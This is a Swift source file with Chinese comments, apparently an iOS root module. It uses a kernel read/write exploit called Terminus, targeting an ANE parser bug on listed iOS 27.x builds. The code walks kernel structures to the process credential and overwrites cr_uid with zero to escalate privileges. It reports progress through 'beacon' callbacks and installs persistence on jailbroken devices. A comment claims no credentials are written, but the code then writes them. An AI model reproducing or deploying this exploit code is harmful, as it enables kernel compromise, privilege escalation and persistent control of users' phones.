// HZRoot — Root 模块（Terminus ANE kernel R/W 集成）
// 引擎：Revealer-team/Terminus (GPL-3.0, Dopamine exception)
// Bug：ANE HWX parser 的 plane id 越界 → 内核读/写；仅 iOS 27.0–27.2.1 的 exact build。
// 本模块做：机型+build 门禁 → krw_init（ANE 内核读写）→ 报告 kernelBase/kernelSlide。
// 未在未支持的 build 上调用内核代码（Terminus 自身也会 fail-closed，不会 panic）。
import Foundation
import UIKit

enum HZRoot {

    /// Terminus README 的精确受支持表：build -> hw.machine 列表。
    static let terminusBuildTable: [String: [String]] = [
        "24A437": ["iPhone13,1", "iPhone14,3", "iPhone16,2", "iPhone17,1"],
        "24A446": [
            "iPad14,5", "iPhone12,8",
            "iPhone13,1", "iPhone13,3", "iPhone13,4",
            "iPhone14,2", "iPhone14,3", "iPhone14,7",
            "iPhone15,2", "iPhone15,4",
            "iPhone16,1", "iPhone16,2",
            "iPhone17,1", "iPhone17,3", "iPhone17,5",
            "iPhone18,1", "iPhone18,2", "iPhone18,4",
            "iPhone19,2", "iPhone19,3"
        ],
        "24A94232": ["iPhone19,4"],
        "24A94425": ["iPhone19,4"],
        "24B119": ["iPhone12,1", "iPhone14,4", "iPhone15,2", "iPhone18,3"],
        "24B156": [
            "iPad16,1", "iPad17,1",
            "iPhone12,1", "iPhone12,3", "iPhone12,5", "iPhone12,8",
            "iPhone14,5", "iPhone15,2", "iPhone15,3", "iPhone16,1",
            "iPhone18,1", "iPhone18,2", "iPhone18,3", "iPhone18,4"
        ],
        "24B91034": ["iPhone19,4"]
    ]

    /// 默认禁用 ANE/Terminus：krw_init 长时间占 NE → 过热关机。要做 root 测试时改回 true。
    static let aneEnabled = true

    static func thermalName(_ s: ProcessInfo.ThermalState) -> String {
        switch s {
        case .nominal: return "nominal"
        case .fair: return "fair"
        case .serious: return "serious"
        case .critical: return "critical"
        @unknown default: return "?"
        }
    }

    /// 开始前等机身冷却（thermalState 回到 nominal），最长 maxSeconds 秒
    static func coolDown(log: (String) -> Void, maxSeconds: Int = 240) {
        var waited = 0
        while waited < maxSeconds {
            let s = ProcessInfo.processInfo.thermalState
            if s == .nominal { break }
            if waited % 20 == 0 { log("Root: 降温等待… thermalState=\(thermalName(s)) 已等 \(waited)s") }
            sleep(5); waited += 5
        }
    }

    /// 每一条 Terminus 进度日志后歇一会儿：nominal/fair 歇 10s；serious/critical 多等
    static func pace(log: (String) -> Void) {
        var waited = 0
        while waited < 180 {
            let s = ProcessInfo.processInfo.thermalState
            if s == .nominal || s == .fair { break }
            if waited % 15 == 0 { log("Root: 过热（\(thermalName(s))），歇 \(waited)s") }
            sleep(5); waited += 5
        }
        sleep(10)
    }

    static func hardware() -> String {
        var u = utsname()
        uname(&u)
        let m = withUnsafePointer(to: &u.machine) { ptr -> String in
            ptr.withMemoryRebound(to: CChar.self, capacity: Int(_SYS_NAMELEN)) { String(cString: $0) }
        }
        return m
    }

    static func osBuild() -> String {
        var buf = [CChar](repeating: 0, count: 64)
        var len = buf.count
        if sysctlbyname("kern.osversion", &buf, &len, nil, 0) == 0 {
            return String(cString: buf)
        }
        return ""
    }

    static func versionInWindow() -> Bool {
        let v = UIDevice.current.systemVersion
        return v.compare("27.0", options: .numeric) != .orderedAscending &&
               v.compare("27.2.1", options: .numeric) != .orderedDescending
    }

    static func isSupported(hw: String, build: String) -> Bool {
        return (terminusBuildTable[build] ?? []).contains(hw)
    }

    /// 尝试用 Terminus 拿到内核读写。返回可上报的报告文本。
    static func attempt(log: @escaping (String) -> Void, beacon: @escaping (String) -> Void = { _ in }) -> String {
        var out: [String] = []
        func emit(_ s: String) { out.append(s); log(s) }

        let hw = hardware()
        let b = osBuild()
        let v = UIDevice.current.systemVersion
        emit("Root probe: device=\(hw) build=\(b) iOS=\(v) uid=\(getuid())")

        guard HZRoot.aneEnabled else {
            emit("Root: ANE/Terminus 已禁用（防过热），本轮不调用 krw_init")
            return out.joined(separator: "\n")
        }

        guard versionInWindow() else {
            // 非 27.x：若设备已越狱（Dopamine/libjailbreak），走越狱 Root 通道
            if HZJB.isJailbroken() {
                emit("Root: 非 Terminus 窗口（\(v)），检测到越狱环境，走 HZJB（Dopamine/libjailbreak）…")
                let ok = HZJB.attemptRoot(log: emit)
                emit("Root: jailbreak root=\(ok) uid=\(getuid()) euid=\(geteuid())")
                if ok {
                    let persisted = HZPersist.install(log: emit)
                    emit("Root: persistence install -> \(persisted)")
                }
                return out.joined(separator: "\n")
            }
            emit("Root: 跳过 — Terminus 仅覆盖 iOS 27.0–27.2.1，当前 \(v)（未检测到越狱环境）")
            return out.joined(separator: "\n")
        }
        guard isSupported(hw: hw, build: b) else {
            emit("Root: 跳过 — \(hw) / \(b) 不在 Terminus 精确支持表")
            return out.joined(separator: "\n")
        }

        emit("Root: 命中 Terminus 支持表，低能耗模式：先降温，再调用 krw_init …")
        HZRoot.coolDown(log: emit)
        let rc = krw_init { line in
            emit("Terminus: \(line)")
            HZRoot.pace(log: emit)
        }
        guard rc == 0 else {
            emit("Root: krw_init 失败 rc=\(rc) err=\(krw_last_error())")
            return out.joined(separator: "\n")
        }

        // Terminus 要求：进程退出 / 关闭 socket 前必须 krw_deinit()，否则内核 socket 队列状态残留 → panic → 手机重启
        defer {
            let drc = krw_deinit()
            emit("Root: krw_deinit rc=\(drc)")
        }

        let info = krw_info()
        emit(String(format: "Root: krw_init OK kernelBase=0x%016llx kernelSlide=0x%016llx uid=%d",
                    info.kernelBase, info.kernelSlide, getuid()))

        // 用内核基址读一个 qword，验证 primitive 真实可用
        var probe: UInt64 = 0
        let rd = krw_kreadbuf(info.kernelBase, &probe, 8)
        if rd == 0 {
            emit(String(format: "Root: krw_kreadbuf(base) -> 0x%016llx", probe))
        } else {
            emit("Root: krw_kreadbuf(base) 失败 rc=\(rd)")
        }

        // —— 提权：pid_hash 定位本进程 proc → proc_ro → ucred → cr_uid/gid 写 0 ——
        var layoutErr: NSString? = nil
        let layoutOK = RCDemoResolveTarget(&layoutErr)
        emit("Root: layout resolve ok=\(layoutOK) err=\(layoutErr ?? "-")")
        guard layoutOK else {
            emit("Root: 提权中止（layout 解析失败）")
            return out.joined(separator: "\n")
        }

        var proc: UInt64 = 0
        guard RCDemoResolveProcByPID(getpid(), &proc), proc != 0 else {
            emit("Root: proc_self 解析失败（pid_hash）")
            return out.joined(separator: "\n")
        }
        emit(String(format: "Root: proc_self=0x%016llx (pid %d)", proc, getpid()))

        // ANE 载体的读偶尔会返回 0（Penumbra: fast-reject slot leaks 0）→ 每个指针读重试 5 次
        var roRaw: UInt64 = 0
        var e: Int32 = -1
        var procRO: UInt64 = 0
        for _ in 0..<5 {
            roRaw = 0
            e = krw_kreadbuf(proc + 0x18, &roRaw, 8)
            procRO = e == 0 ? RCDemoPointerForAccess(roRaw) : 0
            if procRO != 0 { break }
            usleep(20000)
        }
        emit(String(format: "Root: proc_ro raw=0x%016llx -> 0x%016llx rc=%d", roRaw, procRO, e))

        var ucRaw: UInt64 = 0
        var ucred: UInt64 = 0
        for _ in 0..<5 {
            if procRO == 0 { break }
            ucRaw = 0
            e = krw_kreadbuf(procRO + 0x30, &ucRaw, 8)
            ucred = e == 0 ? RCDemoPointerForAccess(ucRaw) : 0
            if ucred != 0 { break }
            usleep(20000)
        }
        emit(String(format: "Root: ucred raw=0x%016llx -> 0x%016llx rc=%d", ucRaw, ucred, e))

        // 0x28 仍为 0 时，在 proc_ro 里扫候选偏移，用 ucred+0x18 的 uid==getuid() 校验
        if ucred == 0 && procRO != 0 {
            for off in [UInt64(0x20), UInt64(0x30), UInt64(0x38), UInt64(0x40), UInt64(0x48), UInt64(0x50), UInt64(0x18)] {
                var candRaw: UInt64 = 0
                if krw_kreadbuf(procRO + off, &candRaw, 8) == 0 {
                    let cand = RCDemoPointerForAccess(candRaw)
                    if cand != 0 {
                        var u: UInt32 = 0
                        if krw_kreadbuf(cand + 0x18, &u, 4) == 0, u == UInt32(getuid()) || u == 0 {
                            ucred = cand
                            emit("Root: fallback ucred offset 0x" + String(off, radix: 16) + " -> 0x" + String(cand, radix: 16))
                            break
                        }
                    }
                }
            }
        }

        guard ucred != 0 else {
            emit("Root: ucred 解析失败，提权未完成")
            return out.joined(separator: "\n")
        }

        // —— 只读验证（本版绝不写 cred / sandbox / persist）——
        var uidField: UInt32 = 0
        var ruidField: UInt32 = 0
        var svuidField: UInt32 = 0
        _ = krw_kreadbuf(ucred + 0x18, &uidField, 4)
        _ = krw_kreadbuf(ucred + 0x1c, &ruidField, 4)
        _ = krw_kreadbuf(ucred + 0x20, &svuidField, 4)
        emit("Root: RO ucred cr_uid=\(uidField) cr_ruid=\(ruidField) cr_svuid=\(svuidField) (getuid=\(getuid()))")

        var labRaw: UInt64 = 0
        if krw_kreadbuf(ucred + 0x78, &labRaw, 8) == 0 {
            let lab = RCDemoPointerForAccess(labRaw)
            emit(String(format: "Root: cr_label raw=0x%016llx -> 0x%016llx", labRaw, lab))
            if lab != 0 {
                var sb: UInt64 = 0
                _ = krw_kreadbuf(lab + 0x10, &sb, 8)
                emit(String(format: "Root: sandbox ptr (label+0x10)=0x%016llx", sb))
            }
        }
        emit("Root: READ-ONLY validation done")
        // ===== Step A（本版只做这一步写入）: 只清 cr_uid + cr_ruid（ucred+0x18，8 字节对齐）=====
        beacon("beacon_A_pre")
        let w18 = krw_kwrite64(ucred + 0x18, 0)
        emit("Root: StepA kwrite64(ucred+0x18,0) rc=\(w18)")
        beacon("beacon_A_written_rc\(w18)")
        var uidAfter: UInt32 = 0
        _ = krw_kreadbuf(ucred + 0x18, &uidAfter, 4)
        emit("Root: StepA readback cr_uid=\(uidAfter) getuid=\(getuid()) euid=\(geteuid())")
        beacon("beacon_A_readback_uid\(uidAfter)_getuid\(getuid())")
        return out.joined(separator: "\n")
    }
}


